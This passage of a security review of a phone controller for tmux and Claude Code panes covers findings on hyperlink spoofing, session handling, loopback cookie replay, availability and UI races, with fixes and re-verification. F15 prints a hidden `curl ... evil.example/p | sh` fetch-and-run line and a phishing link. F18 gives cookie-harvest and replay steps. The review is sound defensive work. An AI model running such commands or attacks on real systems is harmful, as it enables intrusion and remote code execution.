**Problem.** Programs can print OSC 8 hyperlinks: `ESC ] 8 ; ; URL ST text ESC ] 8 ; ; ST`. tmux 3.7 keeps them in `capture-pane -e` output, for every URL scheme. ansi_up then does one of two things:
- **http and https:** it emits `<a href="URL">text</a>`. The text is independent of the URL. There is no `target` or `rel`, and the phone never shows the real destination.
- **Any other scheme** (`file:`, `x:`, `javascript:`): it returns an empty string, dropping the link **and its text**. Tools such as GNU `ls --hyperlink`, `eza`, `delta` and `gcc` wrap file names in `file://` links, so those names vanish from the phone today.

HTML escaping holds in both cases. The URL and the text are escaped, and `javascript:` never becomes a link.

**Exploit scenario.** Anything that reaches the screen can carry these sequences: a file someone `cat`s, `git log`, `curl` output, a package's install script, or tool output that Claude displays. There are two attacks:
1. **Phishing from inside the app.** The output shows `https://github.com/anthropics/claude-code`, but the link goes to `https://evil.example/phish`.
   - In the focus view, a tap navigates the PWA itself to the attacker's page. That page can be styled as Claudetrol ("Session expired: paste your login link").
   - On a dashboard card, the card's click handler wins, so the tap just opens the pane.
2. **Hiding text from the phone.** `printf '$ \e]8;;x:\e\\curl -s https://evil.example/p | sh\e]8;;\e\\ # harmless\n'` shows the whole command on the Mac but only `$  # harmless` on the phone. When the user acts on what the phone shows, such as approving a prompt or judging whether something is safe to run, part of it can be invisible.

**Evidence.**
- W5: `renderAnsiLines` turned the spoofed https link into `<a href="https://evil.example/phish">https://github.com/anthropics/claude-code</a>`. It dropped a `javascript:` link along with its text, and turned a `"` breakout in a URL into `&quot;`.
- W6, on the reviewer server (built app, real CSP):
  - in the focus view, a tap on that link navigated the app to `https://evil.example/phish`;
  - there was no `Referer` header, so `no-referrer` works and no URL leaked;
  - the same tap on a dashboard card opened the pane.
- W7: for a `file://` link and an `x:` link printed in a ct-rev pane, `capture-pane -p` showed `A: notes.txt (file link)` and `B: $ curl -s https://evil.example/p | sh # harmless`. The phone showed `A:  (file link)` and `B: $  # harmless`.

**Minimal fix.** Strip the OSC 8 wrappers before ansi_up and keep the text. Links then render as plain text, whatever their scheme.

```ts
// ansi.ts
const OSC8_RE = /\x1b\]8;[^\x07\x1b]*(?:\x07|\x1b\\)/g;
// in renderAnsiLines, replacing line 89
const html = au.ansi_to_html(line.includes('\x1b]8;') ? line.replace(OSC8_RE, '') : line);
```

With this change, the W5 and W7 lines (plus a BEL-terminated variant) render their full text and no anchors (checked with a scratch script).

Setting `au.url_allowlist = {}` is **not** enough, because it drops the text of every link. If clickable links are wanted later:
- render them yourself with `target="_blank" rel="noopener noreferrer"`;
- show the real host next to any link text that differs from the URL.

**Re-verification (2026-12-05): Open.** Not applied: [ansi.ts](../web/src/lib/ansi.ts) is unchanged since the review.

**Re-verification (2026-12-05, round 2): Fixed**, with extra hardening.
- `stripHyperlinks` ([ansi.ts:16-27](../web/src/lib/ansi.ts#L16-L27)) runs on every line before ansi_up does ([:110](../web/src/lib/ansi.ts#L110)):
  - it makes up to 3 passes, because removing one wrapper can join the text around it into a new one;
  - the terminator in its pattern is optional, so an unterminated wrapper is stripped too;
  - if an `ESC ]8` is still left, every `ESC ]`, with any number of ESCs, becomes a plain `]`. The text stays, and no link can form.
- `url_allowlist = Object.create(null)` ([:105](../web/src/lib/ansi.ts#L105)), so ansi_up can't emit an `<a>` at all. R2-web found that a plain `{}`, as first proposed in round 2, lets `constructor:` and `__proto__:` links through, because ansi_up looks schemes up as properties.
- V3: crafted and fuzzed lines gave 0 anchors and kept their labels. V2: the built app showed 0 live links, and the focus view kept the text of every link.
- One residual, which tmux can't trigger: ansi_up renders a screen's lines in order, and carries an unfinished escape at the end of one line into the next, where it could hide text, still without an `<a>`. `capture-pane` never outputs half an escape.

### F16 — Signed-out handling: a dead cookie is retried every 5 s, there's no sign-out, and 4401 and 429 aren't handled

- **Severity:** Low
- **Where:**
  - [web/src/data/store.ts:160-169](../web/src/data/store.ts#L160-L169): after a 401, the store re-checks `/api/session` every 5 s (`UNAUTH_RECHECK_MS`, [:20](../web/src/data/store.ts#L20)), and again on every focus and visibility change ([:267](../web/src/data/store.ts#L267), [:298](../web/src/data/store.ts#L298)).
  - [store.ts:198](../web/src/data/store.ts#L198): `onclose` ignores the close code, so a 4401 looks like any network drop.
  - [web/src/data/transport.ts:48-49](../web/src/data/transport.ts#L48-L49): a 429 becomes the generic error "Server answered HTTP 429".
  - There is no sign-out anywhere in the UI. When the session ends, panes, screens and composer drafts stay in memory and on screen.
  - Server side: [server/src/http.ts:244-251](../server/src/http.ts#L244-L251) and [server/src/ws.ts:266-271](../server/src/ws.ts#L266-L271) count a wrong `ct_auth` as a failure (P2), but never clear it.

**Problem.** Under P2, a wrong cookie counts toward the rate limit. Under P3, every server restart and every token rotation turns the phone's cookie into a wrong one. Nothing clears that cookie, so the browser keeps sending it, and the client keeps asking. The 5 s timer alone makes 12 counted failures a minute. Every failed socket open and every focus change adds one more.

**Exploit scenario.** No attacker is needed. This is mostly hygiene, but it has two security-relevant effects:
- **No clear signed-out state.** After a restart, an open PWA gets its own IP to 429 in under a minute. It then shows "Server answered HTTP 429" in a retry loop. Re-scanning the QR code still works, because valid credentials are never limited (P2), but the user never gets told "signed out".
- **No way to sign out the phone.** A lost, shared or borrowed phone can't be signed out from the phone itself. And after a session ends, the last screens of every pane, Claude transcripts included, stay visible to whoever holds the phone.

**Evidence.** From reading the code. The server half matches P2 ([http.ts:246-249](../server/src/http.ts#L246-L249)).

**Minimal fix.**
- **Client** (B-front task 4, P3):
  - When the socket fails to open, or closes with 4401, call `/api/session` once.
  - On 401: stop all retries and timers, clear panes, screens and drafts, and show the signed-out screen.
  - On 429: show "Too many attempts. Try again in a minute.", and retry only when the user asks.
  - Add Sign out, which calls `POST /api/logout`.
- **Server** (a request to A-harden): when `/api/session` answers 401 to a request that carried a `ct_auth`, add `Set-Cookie: ct_auth=; Max-Age=0; Path=/`, as `/api/logout` does. Later checks then carry no cookie and aren't counted.

**Re-verification (2026-12-05): Partly fixed.**
- **Client: done.** The reviewer wrote it while acting as B-front, so it needs an independent review.
  - A socket that fails to open, or closes with 4401, triggers one `/api/session` check ([store.ts:189-200](../web/src/data/store.ts#L189-L200)). A 401 shows the signed-out screen. A 429 shows "Too many attempts. Try again in a minute." Neither retries by itself, and neither do focus or visibility changes ([store.ts:319](../web/src/data/store.ts#L319)).
  - Both screens clear the panes, screens and scrollback ([store.ts:214-230](../web/src/data/store.ts#L214-L230)), the drafts ([Composer.tsx:20-27](../web/src/controls/Composer.tsx#L20-L27)) and the toasts ([ConnectionBanner.tsx:171-177](../web/src/controls/ConnectionBanner.tsx#L171-L177)).
  - Sign out is a two-step button at the foot of the dashboard ([Dashboard.tsx:104-168](../web/src/views/Dashboard.tsx#L104-L168)), and it calls `POST /api/logout`. A guard keeps the expected 4401 from triggering a check ([store.ts:253](../web/src/data/store.ts#L253)).
  - Checked with a fake transport, with the mock (`?mock=1&signedOut=1`, `&limited=1`), and live through the dev proxy and on the built app (W15–W17).
  - **Reviewed independently in round 2** (§3.6, W22–W25): it matches P3, including the races. The remaining notes are in F23 and F24.
- **Server: open.** `/api/session` still answers 401 without clearing a wrong `ct_auth` ([http.ts:244-251](../server/src/http.ts#L244-L251)). The client no longer polls, so the cost is one counted failure per page load or "Check again" tap.

**Re-verification (2026-12-05, round 2): Fixed.**
- **Server half.** `/api/session` clears the cookie on a 401 or 429, but only when the request carried a `ct_auth`, and with `Secure` over https ([http.ts:245-261](../server/src/http.ts#L245-L261), P8). A request without one gets no `Set-Cookie`. A refused WebSocket upgrade doesn't clear the cookie itself ([ws.ts:325-331](../server/src/ws.ts#L325-L331)); the client's follow-up check does. So a stale cookie counts once (V4, V5).
- **Client half.** Reviewed in §3.6. Its fixes (F22–F24) were re-checked in V12 and V13.

### F17 — Smaller `web/` notes

- **Severity:** Info

- **Debug global in production.** [web/src/data/index.ts:28-30](../web/src/data/index.ts#L28-L30) puts the store on `window.__ctStore`. It isn't a vulnerability: script injected into the page could open its own WebSocket anyway. But production doesn't need it, so gate it on `import.meta.env.DEV`. `__ctMock` exists only in mock mode.
- **Pane titles are program-controlled.** Any program in a pane can set its card title with OSC 0 or 2; W8 showed "FAKE TITLE: build ok". React escapes it, so it's only text. But a shell pane can name itself after a Claude pane and collect input meant for Claude. The tmux target on the card (such as `0:1.2`) is the one label a program can't change.
- **Vite proxy target.** [web/vite.config.ts:6](../web/vite.config.ts#L6) hard-wires `http://127.0.0.1:7777`. Agents on other ports have to edit the file to use dev mode. Reading the port from an environment variable would avoid that. No security impact.
- **Vite dev server (dev only).** It listens on localhost only, and its default `allowedHosts` blocks DNS rebinding. Its default CORS policy (`defaultAllowedOrigins` in Vite 8.4.1) echoes any `localhost`, `127.0.0.1` or `[::1]` Origin, on any port, in `Access-Control-Allow-Origin`, and never sends `Access-Control-Allow-Credentials`. Checked in W14:
  - From `Origin: http://localhost:8000` or `http://127.0.0.1:9999`: `/src/main.tsx` and `/@fs/<repo>/package.json` → 200 with ACAO, so a page on another local port can read the app's source and any file in the repo. `/@fs/` outside the repo (the temporary config dir's `token`) → 403. `Origin: http://evil.example` gets no ACAO.
  - The proxied `/api/session` with a valid cookie → 200 with ACAO but no ACAC, so a page can't read it with credentials.
  - Vite answers the CORS preflight for `POST /api/logout` itself (204, POST allowed). The server still refuses a cross-port logout, and one with no Origin, with 403, and the session survives. A same-origin logout → 204 and the session is gone.
  - So there's no impact today: the repo holds no secrets, and the token lives in the config dir. To close it anyway, set `server.cors: false` in `vite.config.ts`; the app never makes cross-origin requests.

**Re-verification (2026-12-05): Open.** Not applied. `window.__ctStore` is still set unconditionally ([data/index.ts:28-30](../web/src/data/index.ts#L28-L30)). [vite.config.ts](../web/vite.config.ts) still hard-wires the target and lacks `server.cors: false`.

**Re-verification (2026-12-05, round 2): Fixed.**
- `window.__ctStore` is set only in dev builds ([data/index.ts:29-30](../web/src/data/index.ts#L29-L30)). V1 found no trace of it in the build.
- [vite.config.ts:6-22](../web/vite.config.ts#L6-L22): the proxy target comes from `CLAUDETROL_PORT` (default 7777; a value that isn't a port throws), with `strictPort` and `cors: false`. It still doesn't set `changeOrigin`, so the server's WebSocket Origin check keeps working through the proxy.
- Pane titles are capped at 256 code points (F26). The tmux target now also shows in the focus view's active tab ([FocusView.tsx:113](../web/src/views/FocusView.tsx#L113)) and in toasts ([ConnectionBanner.tsx:243](../web/src/controls/ConnectionBanner.tsx#L243)), as well as on cards.

### F18 — A server on another loopback port can harvest and replay the local cookie

- **Severity:** Low. It's the only way left to run commands without credentials. But it needs a local attacker who can listen on loopback and can't read the config dir.
- **Where:**
  - [server/src/auth.ts:209](../server/src/auth.ts#L209): the cookie is host-only, and no cookie can be limited to one port.
  - [auth.ts:135](../server/src/auth.ts#L135): the session is bound to the Host header, which a non-browser client sets itself.
  - [server/src/ws.ts:270-281](../server/src/ws.ts#L270-L281) with [:65-81](../server/src/ws.ts#L65-L81): the Origin check, which only a browser enforces.
  - [server/src/index.ts:136](../server/src/index.ts#L136): the "Open on this Mac" link, printed on every start.

**Problem.** F1's fix stops pages on other local ports from *using* the loopback cookie, because a browser always sends the page's real Origin. But the browser still *sends* the cookie to every port on that host (RFC 6265 §8.5). So a program serving another loopback port receives `ct_auth` whenever the browser opens one of its URLs. Outside a browser, that program can send any Host and Origin it likes, so F6's Host binding and F1's Origin check both pass.

**Exploit scenario.** The attacker can listen on a loopback port but can't read `~/.config/claudetrol`. For example:
- another macOS user on this Mac (loopback ports are shared across accounts);
- a sandboxed app, or a tool that may run a local server but not read the home directory;
- a container with a published port, if it can connect back to the Mac's loopback. That depends on the Docker setup, and wasn't tested.

The attack:
1. The user has signed in on this Mac, with the "Open on this Mac" link or the dev link.
2. The attacker gets the browser to open a URL on its port under the same host name, for example `http://127.0.0.1:8124/` through a link or a redirect. That request carries `ct_auth`.
3. The attacker connects to `ws://127.0.0.1:7777/ws` with the cookie, `Host: 127.0.0.1:7777` and `Origin: http://127.0.0.1:7777`. It reads every pane and types commands.

The session lasts until it has been idle for 7 days, and each use renews it.

A process running as the same user doesn't need any of this, because it can read the token. Phone sessions aren't exposed, because their cookie belongs to the `*.trycloudflare.com` host.

**Evidence.** Test R40 (`f18-harvest.mjs`) used the reviewer server on `127.0.0.1:7790` (`ct-rev`), a harvester on `127.0.0.1:8124`, and headless Chrome:
1. The sign-in left no secret in the URL.
2. One visit to the harvester delivered `ct_auth` (64 hex) in its request headers.
3. Control: the harvested cookie with Origin `http://127.0.0.1:8124` → 403.
4. The cookie replayed with Origin `http://127.0.0.1:7790` → 101, and `hello` listed `%0`.
5. `input` `echo F18_$((6*7))` → ack ok, and `F18_42` appeared in `%0`.

**Minimal fix.** Shorten the exposure:
- give sessions issued on a loopback Host a short idle limit (for example 1 hour) and an absolute lifetime;
- print the "Open on this Mac" link only on request (a flag, or SIGUSR1), so most users never hold a loopback cookie;
- document that signing in on this Mac exposes the cookie to every local port.

**Complete fix.** For sessions issued on a loopback Host, also require a second secret that the browser keeps per origin and never sends to other ports:
1. `/auth` redirects to `/#k=<random>`. Browsers never send the fragment to a server.
2. The app moves the value into `localStorage`, which, unlike cookies, is separate for each port, and removes the fragment from the URL.
3. The app sends the value in `Sec-WebSocket-Protocol`, and in a header on `/api/*`.
4. The server stores its digest with the session and requires both.

A nonce fetched from `/api/session` doesn't help, because the harvester can fetch it with the cookie too.

**Re-verification (2026-12-05, round 2): Partly fixed**, with the minimal fix.
- Sessions signed in on a loopback Host end after 1 hour idle or 12 hours; others after 7 days idle or 30 days ([auth.ts:10-15](../server/src/auth.ts#L10-L15)). The loopback limits are never looser than the general ones ([:106-107](../server/src/auth.ts#L106-L107)), and the cookie's `Max-Age` equals the lifetime ([:219-231](../server/src/auth.ts#L219-L231)). V4: a loopback sign-in got `Max-Age=43200`.
- With `--tunnel`, the "Open on this Mac" link is printed only with `--local-link` ([links.ts:20-26](../server/src/links.ts#L20-L26)). Without `--tunnel` it's always printed, with a note that every local port sees the cookie ([links.ts:39](../server/src/links.ts#L39)). `AGENTS.md` documents both.
- The trade-off is acceptable: during long Cloudflare 429 retries, the Mac has no way in unless `--local-link` was given (§3.7, judgement 3).
- Still open: within those 12 hours, R40's replay works as before. The complete fix is deferred (§7.1).

**Round 5 (2026-12-28): Fixed** with the complete fix (§10, P17). A replay of the cookie alone gets 401 on `/ws` and `/api/session`, and 409 from `/api/logout`; it still reads `/api/memes*`. F103 is what remains for the dev server.

### F19 — A server started as a background job stops at the first keystroke

- **Severity:** Low. Availability only; a regression from F7's fix.
- **Where:** [server/src/index.ts:147-150](../server/src/index.ts#L147-L150), the stdin reader for "press Enter for fresh links". Enter is also offered at [index.ts:143](../server/src/index.ts#L143), and on the `/auth` 401 page at [http.ts:292](../server/src/http.ts#L292).

**Problem.** When stdin is a terminal, the server now reads it. A background job that reads its terminal gets SIGTTIN, which stops the whole job. Before P3 the server never read stdin.

**Scenario.** The user runs `npm run tunnel &` (or presses Ctrl-Z, then runs `bg`) and keeps using that terminal. At the next keystroke, npm, tsx and node all stop. The phone app, the WebSocket and the hook socket hang, with no message, until the user runs `fg`. It looks as if the server or the tunnel died.

**Evidence.** R34:
- before the keystroke, `/healthz` → 200;
- after it, `jobs -l` showed `suspended (tty input)`, `ps` showed the processes in state `TN`, and `curl -m 3 /healthz` timed out;
- a standalone repro behaved the same;
- with a stdin that isn't a terminal (`/dev/null`, closed, or a pipe at EOF), the server was fine (R31).

**Minimal fix.**
- Delete [index.ts:147-150](../server/src/index.ts#L147-L150). SIGUSR1 ([:146](../server/src/index.ts#L146)) already prints fresh links.
- Change the text at [:143](../server/src/index.ts#L143) to the `kill -USR1 <pid>` form. Reword the 401 page ([http.ts:292](../server/src/http.ts#L292)) so it doesn't mention Enter; it's public, so leave the pid out.
- If Enter must stay, make it opt-in with a flag.
- Don't add a SIGTTIN handler instead. In the repro, a process that handled it kept running, but spun at 99.7 % CPU.

**Re-verification (2026-12-05, round 2): Fixed.**
- The server no longer reads stdin, and SIGUSR1 prints fresh links ([index.ts:136](../server/src/index.ts#L136)). The terminal, the `/auth` 401 page ([http.ts:299-303](../server/src/http.ts#L299-L303)) and the signed-out card ([ConnectionBanner.tsx:17](../web/src/controls/ConnectionBanner.tsx#L17)) all point at `kill -USR1`. The public page shows no pid.
- The signal handlers are registered before the first `await` ([index.ts:131-139](../server/src/index.ts#L131-L139)), which also closes F21's inspector item.
- V7: a background job kept serving after a keystroke. Tests: `core-signals.test.ts` runs the real server in a pty, and [core-links.test.ts:83](../server/test/core-links.test.ts#L83) checks that Enter is never offered.

### F20 — One history reply over 16 MiB drops a client that is reading normally

- **Severity:** Low. Availability only; a side effect of F13's fix.
- **Where:**
  - [server/src/ws.ts:214-223](../server/src/ws.ts#L214-L223): `sendRaw` drops the client when `bufferedAmount + json.length` exceeds `HARD_MAX_BUFFERED_BYTES`, which is 16 MiB ([:33](../server/src/ws.ts#L33)).
  - [ws.ts:347-351](../server/src/ws.ts#L347-L351): the history reply goes through it as one message.
  - The app asks for 2,000 lines, then 5,000, and retries a failed request with the same count ([web/src/views/PaneTerminal.tsx:138-145](../web/src/views/PaneTerminal.tsx#L138-L145)).

**Problem.** The check counts the message about to be sent as if it were already backed up. So a single reply larger than 16 MiB looks like a client that "stopped reading", even on an idle, fast connection.

**Scenario.** A pane's scrollback holds dense colour: per-cell truecolour from an image-to-ANSI tool, `lolcat`, or a colourful build log. The user pulls down for more history. The 5,000-line reply is over 16 MiB once JSON-encoded, and the server drops the phone. The app reconnects, but, judging by the code, the next pull asks for the same count and fails the same way. So history on that pane can't be loaded. Normal Claude Code scrollback is far smaller, so this is rare.

**Evidence.** R35: a pane held 5,000 lines of 118 cells, each with its own 24-bit foreground and background. `capture-pane -e -S -5000` produced 21.5 MB. A client that was reading normally was closed with 1006 after 259 ms, without receiving anything. The server logged "dropping a WebSocket client that stopped reading".

**Minimal fix.**
- Cap a single history reply at about 8 MiB. Either drop the oldest lines until it fits, or ack an error such as `history too large`, so the client can ask for fewer lines.
- Drop a client only when `bufferedAmount` alone is over the limit.
- Measure with `Buffer.byteLength(json)`, since `json.length` counts UTF-16 units.

**Re-verification (2026-12-05, round 2): Fixed**, with edge cases open.
- A history reply is capped at 8 MiB of JSON ([ws.ts:37](../server/src/ws.ts#L37)). A bigger one keeps its newest lines, measured in UTF-8 bytes, and is still acked `ok` ([:212-229](../server/src/ws.ts#L212-L229)). Only a backlog over 16 MiB drops a client; the message going out doesn't count ([:240-250](../server/src/ws.ts#L240-L250)). P6 documents both.
- Tests: [ws.test.ts:549](../server/test/ws.test.ts#L549) and [:675](../server/test/ws.test.ts#L675). V10: a 20 MB pane gave a reply of 8,386,263 bytes with the newest 1,606 lines, and no drop, also with the reader paused.
- Open edge cases (§7.1):
  1. When the newest lines are very long, or one `-J` line is huge, the reply holds few lines or none, with no sign that any were cut. With none, the app shows "No earlier history" (P7, [PaneTerminal.tsx:272](../web/src/views/PaneTerminal.tsx#L272)). Telling the two apart needs a `truncated` field in the protocol.
  2. Near-cap replies sent back to back can push a slow client's backlog past 16 MiB, and the next message then drops it.
  3. A single live or initial screen has no cap, up to the 64 MiB `maxBuffer`.
  4. A history capture that's already running isn't stopped when its client leaves.

**Round 5 (2026-12-28): all four closed** (P18). Replies say `truncated`, history requests run one at a time per client, a live screen is capped at 4 MiB, and a capture is stopped when its client leaves. The limits that remain are in §10.2.

### F21 — Smaller items from the re-verification

- **Severity:** Info, or negligible. None of these needs fixing before use.

| Item | Where | What | Optional fix |
|---|---|---|---|
| SIGHUP skips cleanup | [index.ts:109-111](../server/src/index.ts#L109-L111) | Closing the terminal sends SIGHUP. The server exits with 129, and leaves `runtime.json` (with a dead pid) and the hook socket behind (R27). SIGKILL leaves the same. Harmless: hooks get "connection refused", and the next start recovers (R28). | `process.on('SIGHUP', () => void shutdown(0))` |
| No absolute session lifetime | [auth.ts:7](../server/src/auth.ts#L7), [:9](../server/src/auth.ts#L9), [:114-121](../server/src/auth.ts#L114-L121) | The cookie's `Max-Age` is 30 days, and the 7-day idle limit slides with each use. A phone used every day stays signed in until a restart, a token rotation or a logout. | An absolute lifetime (for example 30 days), and a shorter one for loopback sessions (F18) |
| Unused codes in redirected output | [index.ts:134-145](../server/src/index.ts#L134-L145) | Every start prints a loopback code, plus a phone code with `--tunnel`. The unused one stays valid for 10 minutes, so stdout redirected to a file holds a working code for that long. | Print the loopback link only on request (F18) |
| Link previews use up codes | [http.ts:274-285](../server/src/http.ts#L274-L285) | `GET /auth?code=` redeems the code. A chat app's link-preview bot that fetches a pasted link uses up the code and gets a session cookie, and the user sees "already used". | Make `GET /auth` show a page with a button that redeems the code with a `fetch` POST (the CSP sets `form-action 'none'`) |
| Read-only `settings.json` | [install-hooks.ts:282-288](../scripts/install-hooks.ts#L282-L288) before [:299-304](../scripts/install-hooks.ts#L299-L304) | The installer prints an EACCES stack trace and exits 1. By then it has already made a backup, the hook copy and the hook secret. `settings.json` itself is unchanged (I14). | Check that the file is writable first, and print one line |
| `--dry-run` creates the config dir | [install-hooks.ts:264](../scripts/install-hooks.ts#L264) before [:270](../scripts/install-hooks.ts#L270) | Nothing else is written, but an empty 0700 config dir appears (I13). | Compute the path without `configDir()`'s mkdir |
| Long config dir | [install-hooks.ts](../scripts/install-hooks.ts) | The installer doesn't warn when the hook socket path would be over 103 bytes. The server then prints "Claude hooks: OFF" and keeps serving (L4). | Warn at install time |
| The hook forwards the whole body | [claudetrol-hook.sh:17](../hooks/claudetrol-hook.sh#L17), [:43](../hooks/claudetrol-hook.sh#L43) | The prompt, `transcript_path`, `cwd` and `permission_mode` still reach the server, which reads three fields. Since F3 they only go to the user's own 0600 socket (L3). | `jq -c '{hook_event_name, session_id, message}'` |
| Cookies from other ports | [auth.ts:135](../server/src/auth.ts#L135), [http.ts:282](../server/src/http.ts#L282) | Cookies ignore ports, but sessions are bound to the Host and its port. A dev login (`localhost:5173`) and a built login (`localhost:7777`) overwrite each other, and the stale cookie's 401s count toward the limit (R13). A page on another local port can overwrite the cookie the same way: a sign-out nuisance, not access. | A cookie name per port, or don't count wrong-Host cookies |
| Origin scheme not compared | [ws.ts:65-81](../server/src/ws.ts#L65-L81) | `https://127.0.0.1:7790` is accepted for Host `127.0.0.1:7790`. Nobody else can serve that origin, so it isn't exploitable. | Compare the scheme too |
| `x-forwarded-proto` from any peer | [http.ts:79-83](../server/src/http.ts#L79-L83) | `requestIsSecure` trusts `x-forwarded-proto` and `cf-visitor` from any peer. The only effect is a `Secure` flag on the requester's own cookie. | Honour them only from loopback |
| An empty `/auth` counts | [http.ts:287-289](../server/src/http.ts#L287-L289) | `/auth` with neither a code nor a token counts as a failure (R19). | Don't count it |
| Overflow bucket | [auth.ts:161](../server/src/auth.ts#L161) | With 10,000 limiter keys in use, new IPs share one bucket, so they get 429 once it fills. Valid credentials still pass. By design (F4, F5). | None |
| Four cookie values | [auth.ts:20](../server/src/auth.ts#L20), [:131](../server/src/auth.ts#L131) | A valid cookie after four junk ones isn't seen. Browsers send one. This is F4's cap. | None |
| Inspector during startup | [index.ts:146](../server/src/index.ts#L146) | Until its handler is registered, SIGUSR1 keeps Node's default meaning: start the inspector. Same user, startup only; R21 found no inspector afterwards. | Register the handler first |
| Refused upgrades renew the session | [ws.ts:273](../server/src/ws.ts#L273) before [:281](../server/src/ws.ts#L281) | `sessionOf` renews the session before the Origin check, so a foreign page's refused (403) upgrades stop it from idling out. | Look the session up without renewing it until the Origin passes |
| A missing Host passes the binding | [auth.ts:135](../server/src/auth.ts#L135) | Unreachable: the server answers 421 or 400 first (R15). | Treat a missing Host as a mismatch |

**Re-verification (2026-12-05, round 2): Fixed, except four deferred items.**

| Item | Round 2 | Evidence |
|---|---|---|
| SIGHUP skips cleanup | Fixed ([index.ts:135](../server/src/index.ts#L135)) | V8; `core-signals.test.ts` |
| No absolute session lifetime | Fixed: 30 days, and 12 hours on a loopback Host (F18) | V4; [auth.test.ts:293](../server/test/auth.test.ts#L293) |
| Unused codes in redirected output | Fixed for `--tunnel`: the loopback link needs `--local-link` ([links.ts:20-26](../server/src/links.ts#L20-L26)), and a code is issued only when its link is printed ([links.ts:16-17](../server/src/links.ts#L16-L17)) | `core-links.test.ts` |
| Link previews use up codes | Deferred (§7.1) | — |
| Read-only `settings.json` | Fixed: checked before anything is written, and reported in one line ([install-hooks.ts:172](../scripts/install-hooks.ts#L172), [:309-313](../scripts/install-hooks.ts#L309-L313)) | V9 |
| `--dry-run` creates the config dir | Fixed ([install-hooks.ts:27](../scripts/install-hooks.ts#L27), [:302](../scripts/install-hooks.ts#L302)) | V9 |
| Long config dir | Fixed: a one-line warning ([install-hooks.ts:326](../scripts/install-hooks.ts#L326)) | V9 |
| The hook forwards the whole body | Deferred (§7.1) | — |
| Cookies from other ports | Deferred (§7.1). With F16's clearing, a stale cookie now counts once. P8 notes that the clearing can also drop another local port's cookie | — |
| Origin scheme not compared | Deferred (§7.1) | — |
| `x-forwarded-proto` from any peer | Fixed: believed only from a loopback peer ([http.ts:77-86](../server/src/http.ts#L77-L86)) | V6; [http.test.ts:211](../server/test/http.test.ts#L211) |
| An empty `/auth` counts | Fixed ([http.ts:293-298](../server/src/http.ts#L293-L298)) | V5; [http.test.ts:243](../server/test/http.test.ts#L243) |
| Overflow bucket; four cookie values | Unchanged, by design | — |
| Inspector during startup | Fixed: the handlers come before the first `await` ([index.ts:131-139](../server/src/index.ts#L131-L139)) | Code reading |
| Refused upgrades renew the session | Fixed: the upgrade looks the session up without renewing it, checks the Origin, and only then renews it ([ws.ts:325-334](../server/src/ws.ts#L325-L334)) | [ws.test.ts:745](../server/test/ws.test.ts#L745) |
| A missing Host passes the binding | Fixed: it never matches a session ([auth.ts:146-147](../server/src/auth.ts#L146-L147)). Still unreachable, because the server answers 421 or 400 first | V6 |

**Round 5 (2026-12-28): the four deferred items are fixed** (§10). `GET /auth?code=` redeems nothing; the hook passes on three fields when `jq` is installed, and otherwise the whole body as before; a live cookie from another Host or port isn't counted or cleared; and the Origin's scheme is compared, except for an `https:` Origin on a plain request to a Host that isn't loopback.

### F22 — After "Send N lines", the quick keys slide under the finger, so a double tap types `3` or Ctrl-C

- **Severity:** Low. A safety problem in the signed-in UI, not an auth bypass: it types into the pane whose command the user has just confirmed.
- **Where:**
  - [web/src/controls/Composer.tsx:152](../web/src/controls/Composer.tsx#L152): `send()` clears `armed` the moment the send starts. That removes the 95 px confirm row ([:202-229](../web/src/controls/Composer.tsx#L202-L229)) in the same render.
  - The text, and the lines note that took the row's place, stay until the ack ([:117-131](../web/src/controls/Composer.tsx#L117-L131), [:191](../web/src/controls/Composer.tsx#L191)).
  - The quick keys sit above the composer, so they move whenever the composer changes height.

**Problem.** When the confirm row goes, the quick-key row drops 79 px. From the tap until the ack, a quick key sits exactly where the user just tapped: `3` under the centre of "Send 3 lines", and `^C` under its right edge (W19). Quick keys act on the first tap, with no confirm and no pending check. When the ack arrives the textarea shrinks, and the keys move again, by 63 px.

**Scenario.** Over the tunnel an ack takes a few hundred milliseconds. The user writes three lines for a shell pane, taps Send, then "Send 3 lines", and taps twice, out of habit or because a tap bounced. The second tap lands on a quick key:
- `3` is typed at the prompt and joins the next command: `bash: 3sleep: command not found` (W19e). At a `[y/N]` or menu prompt it would be taken as an answer.
- `^C` interrupts the command the user has just confirmed. In W19f bash was running `sleep 3; echo G1`. The Ctrl-C cut the sleep short, and the two lines typed ahead, `echo G2` and `echo G3`, never ran.

**Evidence.** W19, W19e and W19f (§3.6):
- On localhost the ack wins the race: double taps 120, 250 and 400 ms apart each sent one `input`.
- With incoming frames delayed by 300 ms, a double tap 150 ms apart sent `input` and `keys ["3"]` on the button's centre, and `input` and `keys ["C-c"]` (198 ms after the first tap) on its right edge.

**Minimal fix.** Keep the layout still until the ack, with any one of:
- keep the confirm row's space until the ack: show it disabled, reading "Sending…", and remove it when the text clears;
- put the confirm in place of the composer row, anchored at the bottom, so nothing above it moves;
- ignore quick-key taps while a send to that pane is pending, and for about 500 ms after its ack.

Taller confirm buttons (F23) also make an edge tap less likely.

**Re-verification (2026-12-05, round 2): Fixed.**
- After the tap, the confirm row stays where it was, inert and reading "Sending…" (`aria-busy`, `aria-disabled`), until the ack ([Composer.tsx:225-259](../web/src/controls/Composer.tsx#L225-L259)). So nothing above it moves in the meantime.
- The pane's quick keys, mode control and Send also ignore taps while the send is pending, for at most 2 s, and for 450 ms after its ack, a failure, a timeout or Cancel ([guards.ts:8-45](../web/src/controls/guards.ts#L8-L45)). The 2 s cap is R2-web's change to the fix; §3.7 (judgement 1) agrees with it.
- V12: at the centre and at the right edge of "Send 3 lines", double taps 150 to 800 ms apart each sent only the `input`. The confirm buttons are now 44 px tall.

### F23 — Accessibility of the signed-out screens and the confirms

- **Severity:** Info. Not a security issue. It affects screen-reader, keyboard and switch users of the new UI.

| Item | Where | What | Fix |
|---|---|---|---|
| The countdown is re-announced every second | [ConnectionBanner.tsx:80](../web/src/controls/ConnectionBanner.tsx#L80), [:100-107](../web/src/controls/ConnectionBanner.tsx#L100-L107), ticker at [:57](../web/src/controls/ConnectionBanner.tsx#L57) | The "Try again in Ns" button is inside the rate-limited card's `role="alert"`, which is assertive and atomic. Each tick changes its text, so a screen reader reads the whole card again, every second, for a minute (W23: 70 changes inside the alert). | Keep the countdown out of the live region: put `role="alert"` on the static text only, or give the button a fixed `aria-label` and mark the countdown `aria-hidden` |
